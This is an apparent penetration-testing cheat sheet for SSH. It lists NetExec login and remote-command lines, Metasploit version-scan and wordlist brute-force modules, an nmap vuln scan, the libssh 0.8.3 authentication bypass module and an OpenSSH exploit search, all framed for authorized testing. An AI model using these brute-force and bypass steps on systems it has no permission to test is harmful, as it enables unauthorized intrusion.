# SSH


SSH normally listens on TCP 22. Validate credentials first, then test command execution or key-based access when authorized.

## NetExec Authentication

```bash
nxc ssh <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc ssh <TARGET_IP> -u '<USERNAME>' --key-file <KEY_FILE>
```

## Command Execution

```bash
nxc ssh <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'uname -a'
```

## Metasploit Enumeration & Brute Force

### Version Enumeration

```text
msfconsole
use auxiliary/scanner/ssh/ssh_version
set RHOSTS <TARGET_IP>
exploit
```

### SSH Login / Brute Force

```text
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <TARGET_IP>
set USER_FILE /usr/share/metasploit-framework/data/wordlists/common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/common_passwords.txt
set STOP_ON_SUCCESS true
set VERBOSE true
exploit
```

Single credential login:

```text
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <TARGET_IP>
set USERNAME <USERNAME>
set PASSWORD <PASSWORD>
exploit
```

## Exploitation

### `libssh 0.8.3`

```bash
nmap -sS -sV --script=vuln <TARGET_IP>
```

If `libssh 0.8.3` is detected, use Metasploit's `libssh` authentication bypass module (`set RHOSTS`, `set SPAWN_PTY true`, `exploit`, then `sessions -i <ID>`).

### OpenSSH Exploits

```bash
searchsploit OpenSSH 7.1
```

## Notes

* Confirm the login user and host before running commands.
* Prefer a single command over an interactive shell when it proves the same point.
* Record the authentication method, key fingerprint if relevant, and command output.
* Remove any uploaded files during cleanup where authorized.
